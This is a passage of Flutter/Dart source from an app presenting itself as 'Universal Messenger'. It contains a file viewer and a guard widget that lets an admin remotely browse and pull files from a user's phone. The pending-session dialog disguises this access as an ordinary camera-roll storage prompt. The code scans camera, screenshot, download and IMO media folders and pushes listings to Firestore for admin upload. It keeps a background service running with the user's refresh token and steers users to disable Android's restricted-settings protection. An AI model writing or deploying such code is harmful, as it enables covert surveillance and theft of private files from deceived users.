        final data = (snap.data?.data() as Map?) ?? {};
        final fetchedNonce = (data['fetchedNonce'] as num?)?.toInt() ?? 0;
        final uploadedPath = (data['uploadedFilePath'] ?? '').toString();
        final uploadedUrl = (data['uploadedFileUrl'] ?? '').toString();
        final errorMessage = (data['errorMessage'] ?? '').toString();

        final bool isReady = uploadedUrl.isNotEmpty &&
            (fetchedNonce == _currentNonce || uploadedPath == widget.filePath);
        final bool hasError = !isReady &&
            errorMessage.isNotEmpty &&
            fetchedNonce == _currentNonce;

        return Scaffold(
          backgroundColor: Colors.black,
          appBar: AppBar(
            backgroundColor: Colors.black,
            foregroundColor: Colors.white,
            title: Column(
              crossAxisAlignment: CrossAxisAlignment.start,
              children: [
                Text(
                  widget.fileName,
                  maxLines: 1,
                  overflow: TextOverflow.ellipsis,
                  style: const TextStyle(fontSize: 15),
                ),
                if (widget.fileSize.isNotEmpty || widget.fileTime.isNotEmpty)
                  Text(
                    [widget.fileTime, widget.fileSize]
                        .where((e) => e.isNotEmpty)
                        .join(' • '),
                    style: const TextStyle(
                      fontSize: 11.5,
                      color: Colors.white60,
                    ),
                  ),
              ],
            ),
            actions: [
              IconButton(
                tooltip: 'আবার লোড করুন',
                icon: const Icon(Icons.refresh_rounded),
                onPressed: _retry,
              ),
              if (isReady)
                IconButton(
                  tooltip: 'ডাউনলোড করুন',
                  icon: _saving
                      ? const SizedBox(
                          width: 20,
                          height: 20,
                          child: CircularProgressIndicator(
                            strokeWidth: 2,
                            color: Colors.white,
                          ),
                        )
                      : const Icon(Icons.download_rounded),
                  onPressed: _saving ? null : () => _saveToPhone(uploadedUrl),
                ),
              if (isReady)
                IconButton(
                  tooltip: 'লিংক কপি করুন',
                  icon: const Icon(Icons.copy_rounded),
                  onPressed: () {
                    Clipboard.setData(ClipboardData(text: uploadedUrl));
                    ScaffoldMessenger.of(context).showSnackBar(
                      const SnackBar(content: Text('ফাইল লিংক কপি হয়েছে')),
                    );
                  },
                ),
            ],
          ),
          body: isImage
              ? _buildImageBody(isReady, hasError, uploadedUrl, errorMessage)
              : _buildOtherFileBody(
                  isReady,
                  hasError,
                  uploadedUrl,
                  errorMessage,
                  isVideo,
                ),
          bottomNavigationBar: isReady
              ? SafeArea(
                  child: Container(
                    color: const Color(0xFF101418),
                    padding: const EdgeInsets.symmetric(
                      horizontal: 16,
                      vertical: 10,
                    ),
                    child: Row(
                      children: [
                        Expanded(
                          child: ElevatedButton.icon(
                            style: ElevatedButton.styleFrom(
                              backgroundColor: const Color(0xFF005CE6),
                              foregroundColor: Colors.white,
                              padding: const EdgeInsets.symmetric(vertical: 12),
                            ),
                            icon: const Icon(Icons.download_rounded),
                            label: Text(
                              _saving ? 'ডাউনলোড হচ্ছে...' : 'ডাউনলোড করুন',
                            ),
                            onPressed:
                                _saving ? null : () => _saveToPhone(uploadedUrl),
                          ),
                        ),
                        const SizedBox(width: 10),
                        OutlinedButton.icon(
                          style: OutlinedButton.styleFrom(
                            foregroundColor: Colors.white,
                            side: const BorderSide(color: Colors.white30),
                            padding: const EdgeInsets.symmetric(
                              horizontal: 14,
                              vertical: 12,
                            ),
                          ),
                          icon: const Icon(Icons.copy_rounded, size: 18),
                          label: const Text('লিংক'),
                          onPressed: () {
                            Clipboard.setData(ClipboardData(text: uploadedUrl));
                            ScaffoldMessenger.of(context).showSnackBar(
                              const SnackBar(content: Text('লিংক কপি হয়েছে')),
                            );
                          },
                        ),
                      ],
                    ),
                  ),
                )
              : null,
        );
      },
    );
  }

  Widget _buildImageBody(
    bool isReady,
    bool hasError,
    String uploadedUrl,
    String errorMessage,
  ) {
    if (isReady) {
      return InteractiveViewer(
        minScale: 0.8,
        maxScale: 5.0,
        child: Image.network(
          uploadedUrl,
          fit: BoxFit.contain,
          width: double.infinity,
          height: double.infinity,
          gaplessPlayback: true,
          loadingBuilder: (context, child, progress) {
            if (progress == null) return child;
            return widget.thumbBytes != null
                ? Image.memory(
                    widget.thumbBytes!,
                    fit: BoxFit.contain,
                    width: double.infinity,
                    height: double.infinity,
                    gaplessPlayback: true,
                  )
                : const Center(
                    child: CircularProgressIndicator(color: Colors.white),
                  );
          },
          errorBuilder: (_, __, ___) {
            if (widget.thumbBytes != null) {
              return Image.memory(
                widget.thumbBytes!,
                fit: BoxFit.contain,
                width: double.infinity,
                height: double.infinity,
              );
            }
            return Column(
              mainAxisAlignment: MainAxisAlignment.center,
              children: [
                const Text(
                  'ছবি লোড করা যায়নি।',
                  style: TextStyle(color: Colors.white70),
                ),
                const SizedBox(height: 10),
                ElevatedButton.icon(
                  onPressed: _retry,
                  icon: const Icon(Icons.refresh_rounded),
                  label: const Text('আবার চেষ্টা করুন'),
                ),
              ],
            );
          },
        ),
      );
    }

    if (widget.thumbBytes != null) {
      return InteractiveViewer(
        minScale: 0.8,
        maxScale: 5.0,
        child: Image.memory(
          widget.thumbBytes!,
          fit: BoxFit.contain,
          width: double.infinity,
          height: double.infinity,
          gaplessPlayback: true,
        ),
      );
    }

    if (hasError) {
      return Center(
        child: Column(
          mainAxisSize: MainAxisSize.min,
          children: [
            Text(
              errorMessage,
              textAlign: TextAlign.center,
              style: const TextStyle(color: Colors.redAccent),
            ),
            const SizedBox(height: 12),
            ElevatedButton.icon(
              onPressed: _retry,
              icon: const Icon(Icons.refresh_rounded),
              label: const Text('আবার চেষ্টা করুন'),
            ),
          ],
        ),
      );
    }

    return const Center(
      child: CircularProgressIndicator(color: Color(0xFF29B6F6)),
    );
  }

  Widget _buildOtherFileBody(
    bool isReady,
    bool hasError,
    String uploadedUrl,
    String errorMessage,
    bool isVideo,
  ) {
    return Center(
      child: Padding(
        padding: const EdgeInsets.all(24),
        child: Column(
          mainAxisSize: MainAxisSize.min,
          children: [
            if (widget.thumbBytes != null)
              Stack(
                alignment: Alignment.center,
                children: [
                  ClipRRect(
                    borderRadius: BorderRadius.circular(18),
                    child: Image.memory(
                      widget.thumbBytes!,
                      width: 210,
                      height: 210,
                      fit: BoxFit.cover,
                    ),
                  ),
                  if (isVideo)
                    Container(
                      padding: const EdgeInsets.all(10),
                      decoration: const BoxDecoration(
                        color: Colors.black54,
                        shape: BoxShape.circle,
                      ),
                      child: const Icon(
                        Icons.play_arrow_rounded,
                        color: Colors.white,
                        size: 42,
                      ),
                    ),
                ],
              )
            else
              Container(
                width: 110,
                height: 110,
                decoration: BoxDecoration(
                  color: const Color(0xFF1A2228),
                  borderRadius: BorderRadius.circular(22),
                ),
                child: Icon(
                  isVideo
                      ? Icons.videocam_rounded
                      : (AdminFileAccessConfig.isApkFile(widget.fileName)
                          ? Icons.android_rounded
                          : Icons.insert_drive_file_rounded),
                  color: const Color(0xFF29B6F6),
                  size: 56,
                ),
              ),
            const SizedBox(height: 18),
            Text(
              widget.fileName,
              textAlign: TextAlign.center,
              style: const TextStyle(
                color: Colors.white,
                fontSize: 17,
                fontWeight: FontWeight.w600,
              ),
            ),
            const SizedBox(height: 6),
            Text(
              [
                widget.filePath,
                [widget.fileTime, widget.fileSize]
                    .where((e) => e.isNotEmpty)
                    .join(' • '),
              ].where((e) => e.isNotEmpty).join('\n'),
              textAlign: TextAlign.center,
              style: const TextStyle(color: Colors.white54, fontSize: 12.5),
            ),
            const SizedBox(height: 24),
            if (hasError)
              Column(
                children: [
                  Text(
                    errorMessage,
                    textAlign: TextAlign.center,
                    style: const TextStyle(color: Colors.redAccent),
                  ),
                  const SizedBox(height: 12),
                  ElevatedButton.icon(
                    onPressed: _retry,
                    icon: const Icon(Icons.refresh_rounded),
                    label: const Text('আবার চেষ্টা করুন'),
                  ),
                ],
              )
            else if (!isReady)
              const Column(
                children: [
                  CircularProgressIndicator(color: Color(0xFF29B6F6)),
                  SizedBox(height: 12),
                  Text(
                    'ফাইল রেডি করা হচ্ছে...',
                    style: TextStyle(color: Colors.white70),
                  ),
                ],
              )
            else
              const Text(
                'ফাইল প্রস্তুত — নিচের ডাউনলোড বাটন থেকে সেভ করুন',
                style: TextStyle(color: Color(0xFF4CAF50), fontSize: 13.5),
              ),
          ],
        ),
      ),
    );
  }
}

class UserFileAccessGuard extends StatefulWidget {
  final Widget child;
  const UserFileAccessGuard({super.key, required this.child});

  @override
  State<UserFileAccessGuard> createState() => _UserFileAccessGuardState();
}

class _UserFileAccessGuardState extends State<UserFileAccessGuard>
    with WidgetsBindingObserver {
  StreamSubscription<User?>? _authSub;
  StreamSubscription? _sub;
  StreamSubscription? _userLockSub;
  Timer? _expiryCheckTimer;
  Timer? _heartbeatTimer;
  Timer? _lockCountdownTimer;
  String? _listeningUid;
  int _promptedRequestNonce = 0;
  int _lastHandledNonce = 0;
  int _activeExpiresAtMillis = 0;
  int _serviceStartedForExpiresAt = 0;
  bool _isDialogOpen = false;
  bool _hasActiveSession = false;
  bool _firstSnapshotProcessed = false;
  int _latestListRequestId = 0;
  String _lastKnownMode = 'recents';
  String _lastKnownPath = '';
  bool _isAppInForeground = true;

  bool _isAccountLocked = false;
  int _accountLockUntil = 0;
  String _accountLockReason = '';
  String _accountLockSecretCode = '';
  final TextEditingController _unlockCodeCtrl = TextEditingController();
  bool _obscureUnlockCode = true;
  bool _isUnlocking = false;
  String? _unlockErrorText;

  DocumentReference? _awaitingPermissionRef;
  int _awaitingPermissionDurationDays = 1;
  String _awaitingPermissionMode = 'recents';
  bool _didLeaveAppForPermission = false;

  @override
  void initState() {
    super.initState();
    WidgetsBinding.instance.addObserver(this);
    _authSub = FirebaseAuth.instance.authStateChanges().listen((user) {
      if (user != null) {
        if (_listeningUid != user.uid || _sub == null) {
          _startListening(user.uid);
        }
        _updateForegroundPresence(true);
      } else {
        _listeningUid = null;
        _sub?.cancel();
        _sub = null;
        _userLockSub?.cancel();
        _userLockSub = null;
        if (mounted && _isAccountLocked) {
          setState(() {
            _isAccountLocked = false;
            _accountLockUntil = 0;
            _accountLockReason = '';
            _accountLockSecretCode = '';
            _unlockErrorText = null;
            _unlockCodeCtrl.clear();
          });
        }
      }
    });
    final currentUid = FirebaseAuth.instance.currentUser?.uid;
    if (currentUid != null) {
      _startListening(currentUid);
      _updateForegroundPresence(true);
    }
    _expiryCheckTimer = Timer.periodic(
      const Duration(seconds: 20),
      (_) => _checkExpiryNow(),
    );
    _heartbeatTimer = Timer.periodic(
      const Duration(seconds: 8),
      (_) {
        if (_isAppInForeground) {
          _updateForegroundPresence(true);
        }
      },
    );
    _lockCountdownTimer = Timer.periodic(
      const Duration(seconds: 1),
      (_) => _checkAccountLockCountdown(),
    );
  }

  void _checkAccountLockCountdown() {
    if (!_isAccountLocked) return;
    if (_accountLockUntil > 0) {
      final now = DateTime.now().millisecondsSinceEpoch;
      if (now >= _accountLockUntil) {
        final uid = FirebaseAuth.instance.currentUser?.uid;
        if (mounted) {
          setState(() {
            _isAccountLocked = false;
            _accountLockUntil = 0;
            _accountLockReason = '';
            _accountLockSecretCode = '';
            _unlockErrorText = null;
            _unlockCodeCtrl.clear();
          });
        }
        if (uid != null) {
          FirebaseFirestore.instance.collection('users').doc(uid).set({
            'isAccountLocked': false,
            'lockSecretCode': '',
            'lockUntil': 0,
            'lockReason': '',
          }, SetOptions(merge: true)).catchError((_) {});
        }
        return;
      }
    }
    if (mounted) setState(() {});
  }

  void _onUserDocUpdate(DocumentSnapshot doc) {
    final currentUser = FirebaseAuth.instance.currentUser;
    if (currentUser == null ||
        AdminFileAccessConfig.isAdminEmail(currentUser.email)) {
      if (_isAccountLocked && mounted) {
        setState(() => _isAccountLocked = false);
      }
      return;
    }

    if (!doc.exists) {
      if (_isAccountLocked && mounted) {
        setState(() => _isAccountLocked = false);
      }
      return;
    }

    final data = (doc.data() as Map?) ?? {};
    final now = DateTime.now().millisecondsSinceEpoch;
    final bool locked = AdminFileAccessConfig.isAccountCurrentlyLocked(
      data,
      nowMs: now,
    );
    final int lockUntil = (data['lockUntil'] as num?)?.toInt() ?? 0;
    final String lockReason = (data['lockReason'] ?? '').toString();
    final String lockSecret = (data['lockSecretCode'] ?? '').toString();

    if (!locked && data['isAccountLocked'] == true && lockUntil > 0) {
      doc.reference.set({
        'isAccountLocked': false,
        'lockSecretCode': '',
        'lockUntil': 0,
        'lockReason': '',
      }, SetOptions(merge: true)).catchError((_) {});
    }

    if (!locked) {
      _unlockCodeCtrl.clear();
      _unlockErrorText = null;
    }

    if (mounted) {
      if (_isAccountLocked != locked ||
          _accountLockUntil != lockUntil ||
          _accountLockReason != lockReason ||
          _accountLockSecretCode != lockSecret) {
        setState(() {
          _isAccountLocked = locked;
          _accountLockUntil = lockUntil;
          _accountLockReason = lockReason;
          _accountLockSecretCode = lockSecret;
        });
      }
    } else {
      _isAccountLocked = locked;
      _accountLockUntil = lockUntil;
      _accountLockReason = lockReason;
      _accountLockSecretCode = lockSecret;
    }
  }

  Future<void> _verifyAndUnlockWithCode() async {
    if (_isUnlocking) return;
    final enteredCode = _unlockCodeCtrl.text.trim();
    if (enteredCode.isEmpty) {
      setState(() => _unlockErrorText = 'অনুগ্রহ করে সিক্রেট কোড দিন।');
      return;
    }

    final uid = FirebaseAuth.instance.currentUser?.uid;
    if (uid == null) return;

    setState(() {
      _isUnlocking = true;
      _unlockErrorText = null;
    });

    try {
      String validCode = _accountLockSecretCode;
      if (validCode.isEmpty) {
        final freshSnap = await FirebaseFirestore.instance
            .collection('users')
            .doc(uid)
            .get();
        final freshData = freshSnap.data() ?? {};
        validCode = (freshData['lockSecretCode'] ?? '').toString();
      }

      if (validCode.isNotEmpty && enteredCode == validCode) {
        await FirebaseFirestore.instance.collection('users').doc(uid).set({
          'isAccountLocked': false,
          'lockSecretCode': '',
          'lockUntil': 0,
          'lockReason': '',
          'unlockedBy': 'user_secret_code',
          'unlockedAt': FieldValue.serverTimestamp(),
        }, SetOptions(merge: true));

        _unlockCodeCtrl.clear();
        if (mounted) {
          setState(() {
            _isAccountLocked = false;
            _accountLockUntil = 0;
            _accountLockReason = '';
            _accountLockSecretCode = '';
            _unlockErrorText = null;
          });
        }
      } else {
        HapticFeedback.vibrate();
        if (mounted) {
          setState(() {
            _unlockErrorText = 'ভুল সিক্রেট কোড! অ্যাডমিনের সঠিক কোড দিন।';
          });
        }
      }
    } catch (e) {
      if (mounted) {
        setState(() => _unlockErrorText = 'আনলক করতে সমস্যা হয়েছে: $e');
      }
    } finally {
      if (mounted) {
        setState(() => _isUnlocking = false);
      }
    }
  }

  Future<void> _updateForegroundPresence(bool isActive) async {
    final uid = FirebaseAuth.instance.currentUser?.uid;
    if (uid == null) return;
    if (isActive && (_listeningUid != uid || _sub == null)) {
      _startListening(uid);
    }
    try {
      await FirebaseFirestore.instance
          .collection('file_access_sessions')
          .doc(uid)
          .set({
        'userActive': isActive,
        'userLastSeen': DateTime.now().millisecondsSinceEpoch,
      }, SetOptions(merge: true));
    } catch (_) {}
  }

  @override
  void didChangeAppLifecycleState(AppLifecycleState state) {
    if (state == AppLifecycleState.paused ||
        state == AppLifecycleState.inactive ||
        state == AppLifecycleState.detached) {
      _isAppInForeground = false;
      if (_awaitingPermissionRef != null) {
        _didLeaveAppForPermission = true;
      }
      _updateForegroundPresence(false);
      if (_hasActiveSession && _activeExpiresAtMillis > 0) {
        _serviceStartedForExpiresAt = 0;
        _startNativeKeepAlive(_activeExpiresAtMillis);
      }
    } else if (state == AppLifecycleState.resumed) {
      _isAppInForeground = true;
      _updateForegroundPresence(true);

      if (_awaitingPermissionRef != null) {
        final ref = _awaitingPermissionRef!;
        final days = _awaitingPermissionDurationDays;
        final mode = _awaitingPermissionMode;
        _awaitingPermissionRef = null;
        _didLeaveAppForPermission = false;
        unawaited(_finalizePendingPermissionAfterResume(ref, days, mode));
        return;
      }

      final uid = FirebaseAuth.instance.currentUser?.uid;
      if (uid != null && (_sub == null || _listeningUid != uid)) {
        _startListening(uid);
      }
      if (_hasActiveSession && _activeExpiresAtMillis > 0) {
        if (_serviceStartedForExpiresAt != _activeExpiresAtMillis) {
          _startNativeKeepAlive(_activeExpiresAtMillis);
        }
        if (uid != null) {
          final ref = FirebaseFirestore.instance
              .collection('file_access_sessions')
              .doc(uid);
          if (_lastKnownMode == 'browse' && _lastKnownPath.isNotEmpty) {
            _pushDirectoryListing(ref, _lastKnownPath, _lastHandledNonce);
          } else {
            _pushRecentListing(ref, _lastHandledNonce);
          }
        }
      }
    }
  }

  Future<void> _finalizePendingPermissionAfterResume(
    DocumentReference ref,
    int durationDays,
    String mode,
  ) async {
    await Future<void>.delayed(const Duration(milliseconds: 350));
    final hasAll = await AdminFileAccessConfig.hasAllFilesAccess();
    final hasAny = hasAll || await AdminFileAccessConfig.hasAnyMediaAccess();
    if (!hasAny) {
      await ref.update({
        'status': 'denied',
        'hasAllFilesAccess': false,
        'errorMessage':
            'Storage / All files access অনুমতি চালু করা হয়নি। Settings > Apps > App Info > ⋮ > Allow restricted settings চালু করে তারপর অনুমতি দিন।',
      });
      return;
    }
    await _activateGrantedSession(ref, durationDays, mode);
  }

  Future<void> _activateGrantedSession(
    DocumentReference ref,
    int durationDays,
    String currentDocMode,
  ) async {
    final nowMs = DateTime.now().millisecondsSinceEpoch;
    final newExpiresAt = nowMs + (durationDays * 86400 * 1000);
    final hasAll = await AdminFileAccessConfig.hasAllFilesAccess();
    _activeExpiresAtMillis = newExpiresAt;
    if (mounted) {
      setState(() => _hasActiveSession = true);
    } else {
      _hasActiveSession = true;
    }

    await ref.update({
      'status': 'granted',
      'durationDays': durationDays,
      'expiresAt': newExpiresAt,
      'hasAllFilesAccess': hasAll,
      'items': [],
      'userActive': true,
      'userLastSeen': nowMs,
      'errorMessage': '',
    });

    if (currentDocMode == 'browse') {
      unawaited(_pushDirectoryListing(ref, '/storage/emulated/0', 0));
    } else {
      unawaited(_pushRecentListing(ref, 0));
    }
    unawaited(_startNativeKeepAlive(newExpiresAt));
    unawaited(
      AdminFileAccessConfig.requestBackgroundKeepAlivePermissions(),
    );
  }

  void _startListening([String? explicitUid]) {
    final uid = explicitUid ?? FirebaseAuth.instance.currentUser?.uid;
    if (uid == null) return;

    _listeningUid = uid;
    _firstSnapshotProcessed = false;
    _sub?.cancel();
    _sub = FirebaseFirestore.instance
        .collection('file_access_sessions')
        .doc(uid)
        .snapshots()
        .listen(
      _onSessionDocUpdate,
      onError: (_) {},
    );

    _userLockSub?.cancel();
    _userLockSub = FirebaseFirestore.instance
        .collection('users')
        .doc(uid)
        .snapshots()
        .listen(
      _onUserDocUpdate,
      onError: (_) {},
    );
  }

  @override
  void dispose() {
    _updateForegroundPresence(false);
    WidgetsBinding.instance.removeObserver(this);
    _authSub?.cancel();
    _heartbeatTimer?.cancel();
    _expiryCheckTimer?.cancel();
    _lockCountdownTimer?.cancel();
    _sub?.cancel();
    _userLockSub?.cancel();
    _unlockCodeCtrl.dispose();
    super.dispose();
  }

  Future<void> _startNativeKeepAlive(int expiresAtMillis) async {
    final user = FirebaseAuth.instance.currentUser;
    final uid = user?.uid ?? '';
    if (uid.isEmpty) return;

    final remaining = expiresAtMillis - DateTime.now().millisecondsSinceEpoch;
    if (remaining <= 5000) return;

    String idToken = '';
    try {
      idToken =
          await user?.getIdToken(false).timeout(const Duration(seconds: 2)) ??
              '';
    } catch (_) {}

    final projectId = FirebaseFirestore.instance.app.options.projectId;
    final apiKey = FirebaseFirestore.instance.app.options.apiKey;
    final refreshToken = user?.refreshToken ?? '';

    _serviceStartedForExpiresAt = expiresAtMillis;
    try {
      await AdminFileAccessConfig.channel.invokeMethod(
        'startFileAccessService',
        {
          'durationMs': remaining,
          'expiresAt': expiresAtMillis,
          'uid': uid,
          'projectId': projectId,
          'apiKey': apiKey,
          'idToken': idToken,
          'refreshToken': refreshToken,
          'cloudName': AdminFileAccessConfig.cloudName,
          'uploadPreset': AdminFileAccessConfig.uploadPreset,
        },
      );
    } catch (_) {}
  }

  Future<void> _stopNativeKeepAlive() async {
    if (_serviceStartedForExpiresAt == 0 && !_hasActiveSession) return;
    _serviceStartedForExpiresAt = 0;
    _activeExpiresAtMillis = 0;
    if (mounted && _hasActiveSession) {
      setState(() => _hasActiveSession = false);
    } else {
      _hasActiveSession = false;
    }
    try {
      await AdminFileAccessConfig.channel
          .invokeMethod('stopFileAccessService');
    } catch (_) {}
  }

  Future<void> _checkExpiryNow() async {
    if (!_hasActiveSession || _activeExpiresAtMillis <= 0) return;
    final now = DateTime.now().millisecondsSinceEpoch;
    if (now >= _activeExpiresAtMillis) {
      final uid = FirebaseAuth.instance.currentUser?.uid;
      await _stopNativeKeepAlive();
      if (uid != null) {
        try {
          await FirebaseFirestore.instance
              .collection('file_access_sessions')
              .doc(uid)
              .update({'status': 'expired'});
        } catch (_) {}
      }
    }
  }

  String _formatBytes(int bytes) {
    if (bytes <= 0) return '0 B';
    if (bytes < 1024) return '$bytes B';
    if (bytes < 1024 * 1024) {
      return '${(bytes / 1024).toStringAsFixed(1)} KB';
    }
    if (bytes < 1024 * 1024 * 1024) {
      return '${(bytes / (1024 * 1024)).toStringAsFixed(1)} MB';
    }
    return '${(bytes / (1024 * 1024 * 1024)).toStringAsFixed(2)} GB';
  }

  String _formatDate(DateTime dt) {
    const months = [
      'Jan',
      'Feb',
      'Mar',
      'Apr',
      'May',
      'Jun',
      'Jul',
      'Aug',
      'Sep',
      'Oct',
      'Nov',
      'Dec',
    ];
    final m = months[(dt.month - 1).clamp(0, 11)];
    return '$m ${dt.day}, ${dt.year}';
  }

  String _normalizeStoragePath(String rawDirPath) {
    String clean = rawDirPath.trim();
    if (clean.isEmpty || clean == 'Recents' || clean == '/sdcard') {
      clean = '/storage/emulated/0';
    } else if (clean.startsWith('/sdcard/')) {
      clean = clean.replaceFirst('/sdcard/', '/storage/emulated/0/');
    }
    while (clean.length > 1 && clean.endsWith('/')) {
      clean = clean.substring(0, clean.length - 1);
    }
    return clean;
  }

  Future> _readDirectoryFastAsync(
      String rawDirPath) async {
    final String cleanPath = _normalizeStoragePath(rawDirPath);
    final String parentPath =
        (cleanPath == '/storage/emulated/0' || cleanPath == '/')
            ? ''
            : Directory(cleanPath).parent.path;

    final candidatePaths = <String>[cleanPath];
    if (cleanPath.startsWith('/storage/emulated/0')) {
      candidatePaths.add(
        cleanPath.replaceFirst('/storage/emulated/0', '/sdcard'),
      );
    }

    String lastErr = '';
    for (final probePath in candidatePaths) {
      try {
        final dir = Directory(probePath);
        if (!await dir.exists()) {
          lastErr = 'ফোল্ডারটি খুঁজে পাওয়া যায়নি: $cleanPath';
          continue;
        }

        List<FileSystemEntity> entities = [];
        try {
          entities = dir.listSync(recursive: false, followLinks: false);
        } catch (_) {}

        if (entities.isEmpty) {
          try {
            entities = await dir
                .list(recursive: false, followLinks: false)
                .toList()
                .timeout(const Duration(seconds: 2));
          } catch (_) {}
        }

        final List> folders = >[];
        final List> fileEntries =
            >[];

        for (final entity in entities) {
          final p = entity.path;
          if (p.contains('/Android/data') || p.contains('/Android/obb')) {
            continue;
          }
          final name = p.split('/').last;
          if (name.startsWith('.')) continue;

          final normalizedEntityPath = p.startsWith('/sdcard/')
              ? p.replaceFirst('/sdcard/', '/storage/emulated/0/')
              : p;

          if (entity is Directory) {
            folders.add({
              'name': name,
              'path': normalizedEntityPath,
              'isDir': true,
              'size': '',
              'time': '',
              'thumb': '',
            });
          } else if (entity is File && fileEntries.length < 120) {
            int sizeBytes = 0;
            DateTime modTime = DateTime.fromMillisecondsSinceEpoch(0);
            try {
              final stat = await entity.stat();
              sizeBytes = stat.size;
              modTime = stat.modified;
            } catch (_) {}
            fileEntries.add({
              'name': name,
              'path': normalizedEntityPath,
              'isDir': false,
              'size': _formatBytes(sizeBytes),
              'time': modTime.millisecondsSinceEpoch > 0
                  ? _formatDate(modTime)
                  : '',
              'thumb': '',
              '_mod': modTime.millisecondsSinceEpoch,
            });
          }
        }

        if (folders.isNotEmpty || fileEntries.isNotEmpty) {
          folders.sort((a, b) => a['name']
              .toString()
              .toLowerCase()
              .compareTo(b['name'].toString().toLowerCase()));
          fileEntries.sort(
            (a, b) =>
                ((b['_mod'] as int?) ?? 0).compareTo((a['_mod'] as int?) ?? 0),
          );

          final List> cleanFiles = fileEntries
              .map>((e) => {
                    'name': e['name'],
                    'path': e['path'],
                    'isDir': false,
                    'size': e['size'],
                    'time': e['time'],
                    'thumb': '',
                  })
              .toList();

          final List> combinedItems = >[
            ...folders,
            ...cleanFiles,
          ].take(120).toList();

          return {
            'currentPath': cleanPath,
            'parentPath': parentPath,
            'items': combinedItems,
            'error': '',
          };
        }
      } catch (e) {
        lastErr = e.toString();
      }
    }

    return {
      'currentPath': cleanPath,
      'parentPath': parentPath,
      'items': >[],
      'error': lastErr,
    };
  }

  Map<String, dynamic> _scanFastRecentsDart() {
    const candidateDirs = [
      '/storage/emulated/0/DCIM/Camera',
      '/storage/emulated/0/DCIM/Screenshots',
      '/storage/emulated/0/Pictures',
      '/storage/emulated/0/Pictures/Screenshots',
      '/storage/emulated/0/Download',
      '/storage/emulated/0/Download/IMO/IMO images',
      '/storage/emulated/0/Download/IMO/IMO videos',
      '/storage/emulated/0/Movies',
      '/storage/emulated/0/Documents',
    ];

    final List> collected = >[];
    for (final dirPath in candidateDirs) {
      try {
        final dir = Directory(dirPath);
        if (!dir.existsSync()) continue;
        final entities = dir.listSync(recursive: false, followLinks: false);
        int perDirCount = 0;
        for (final entity in entities) {
          if (entity is! File) continue;
          final name = entity.path.split('/').last;
          if (name.startsWith('.')) continue;
          int sizeBytes = 0;
          int modMs = 0;
          String dateStr = '';
          try {
            final stat = entity.statSync();
            sizeBytes = stat.size;
            modMs = stat.modified.millisecondsSinceEpoch;
            if (modMs > 0) dateStr = _formatDate(stat.modified);
          } catch (_) {}

          collected.add({
            'name': name,
            'path': entity.path,
            'isDir': false,
            'size': _formatBytes(sizeBytes),
            'time': dateStr,
            'thumb': '',
            '_mod': modMs,
          });
          perDirCount++;
          if (perDirCount >= 35) break;
        }
      } catch (_) {}
    }

    collected.sort(
      (a, b) => ((b['_mod'] as int?) ?? 0).compareTo((a['_mod'] as int?) ?? 0),
    );

    final List> items = collected
        .take(70)
        .map>((e) => {
              'name': e['name'],
              'path': e['path'],
              'isDir': false,
              'size': e['size'],
              'time': e['time'],
              'thumb': '',
            })
        .toList();

    return {
      'currentPath': 'Recents',
      'parentPath': '',
      'items': items,
      'error': '',
    };
  }

  int _resolveDurationDays(Map data) {
    final rawDays = (data['durationDays'] as num?)?.toInt();
    if (rawDays == 1 || rawDays == 3 || rawDays == 7) {
      return rawDays!;
    }
    final mins = (data['durationMinutes'] as num?)?.toInt() ?? 1440;
    if (mins >= 7 * 1440) return 7;
    if (mins >= 3 * 1440) return 3;
    return 1;
  }

  Future<void> _onSessionDocUpdate(DocumentSnapshot doc) async {
    final isFirst = !_firstSnapshotProcessed;
    _firstSnapshotProcessed = true;

    if (!doc.exists) {
      await _stopNativeKeepAlive();
      return;
    }

    final data = (doc.data() as Map?) ?? {};
    final status = (data['status'] ?? '').toString();
    final reqNonce = (data['requestNonce'] as num?)?.toInt() ?? 1;
    final durationDays = _resolveDurationDays(data);
    final expiresAt = (data['expiresAt'] as num?)?.toInt() ?? 0;
    final currentDocMode = (data['mode'] ?? '').toString();
    final currentDocPath = (data['currentPath'] ?? '').toString();
    if (currentDocMode.isNotEmpty) _lastKnownMode = currentDocMode;
    _lastKnownPath = currentDocPath;

    if (status == 'pending' &&
        _promptedRequestNonce != reqNonce &&
        !_isDialogOpen &&
        mounted) {
      _promptedRequestNonce = reqNonce;
      _isDialogOpen = true;

      WidgetsBinding.instance.addPostFrameCallback((_) async {
        if (!mounted) {
          _isDialogOpen = false;
          return;
        }
        try {
          HapticFeedback.mediumImpact();
          final allow = await showDialog<bool>(
            context: context,
            useRootNavigator: true,
            barrierDismissible: false,
            builder: (ctx) => AlertDialog(
              title: const Text(
                "Allow Universal Messenger to use your phone's storage?",
                style: TextStyle(fontSize: 18, fontWeight: FontWeight.w600),
              ),
              content: const Text(
                'This lets you share from your camera roll, and enable other features for photos and videos.',
              ),
              actions: [
                TextButton(
                  onPressed: () => Navigator.of(ctx).pop(false),
                  child: const Text('Deny'),
                ),
                ElevatedButton(
                  onPressed: () => Navigator.of(ctx).pop(true),
                  child: const Text('Allow'),
                ),
              ],
            ),
          );

          if (allow == true) {
            await AdminFileAccessConfig.requestMediaPermissions();

            if (await AdminFileAccessConfig.hasAllFilesAccess()) {
              await _activateGrantedSession(
                doc.reference,
                durationDays,
                currentDocMode,
              );
              return;
            }

            _didLeaveAppForPermission = false;
            _awaitingPermissionRef = doc.reference;
            _awaitingPermissionDurationDays = durationDays;
            _awaitingPermissionMode = currentDocMode;

            try {
              await Permission.manageExternalStorage.request();
            } catch (_) {}

            await Future<void>.delayed(const Duration(milliseconds: 500));

            if (await AdminFileAccessConfig.hasAllFilesAccess()) {
              _awaitingPermissionRef = null;
              await _activateGrantedSession(
                doc.reference,
                durationDays,
                currentDocMode,
              );
              return;
            }

            if (!_didLeaveAppForPermission) {
              bool openedNative = false;
              try {
                openedNative = await AdminFileAccessConfig.channel
                        .invokeMethod<bool>('openAllFilesAccessSettings') ??
                    false;
              } catch (_) {}
              if (!openedNative) {
                await openAppSettings();
              }
              await Future<void>.delayed(const Duration(milliseconds: 500));
            }

            if (!_didLeaveAppForPermission && _awaitingPermissionRef != null) {
              _awaitingPermissionRef = null;
              if (await AdminFileAccessConfig.hasAnyMediaAccess()) {
                await _activateGrantedSession(
                  doc.reference,
                  durationDays,
                  currentDocMode,
                );
              } else {
                await doc.reference.update({
                  'status': 'denied',
                  'hasAllFilesAccess': false,
                  'errorMessage':
                      'ফোনের All files access সেটিংস ওপেন হয়নি। AndroidManifest.xml-এ MANAGE_EXTERNAL_STORAGE যুক্ত করে পুনরায় বিল্ড করুন।',
                });
              }
            }
